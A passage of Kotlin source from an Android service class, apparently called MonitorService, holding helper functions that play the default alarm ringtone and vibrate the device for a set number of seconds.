    // ═══════════════════════════════════════════════════════════════
    // ALARM / VIBRATE
    // ═══════════════════════════════════════════════════════════════

    private fun playAlarm(seconds: Int) {
        scope.launch {
            try {
                val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
                    ?: RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)
                val rt = RingtoneManager.getRingtone(this@MonitorService, uri)
                rt.play()
                delay(seconds * 1000L)
                rt.stop()
            } catch (_: Exception) {}
        }
    }

    private fun vibrate(seconds: Int) {
        try {
            val vib = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                getSystemService(VibratorManager::class.java).defaultVibrator
            else @Suppress("DEPRECATION") getSystemService(VIBRATOR_SERVICE) as Vibrator
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                vib.vibrate(VibrationEffect.createOneShot(seconds * 1000L, VibrationEffect.DEFAULT_AMPLITUDE))
            else @Suppress("DEPRECATION") vib.vibrate(seconds * 1000L)
        } catch (_: Exception) {}
    }
}
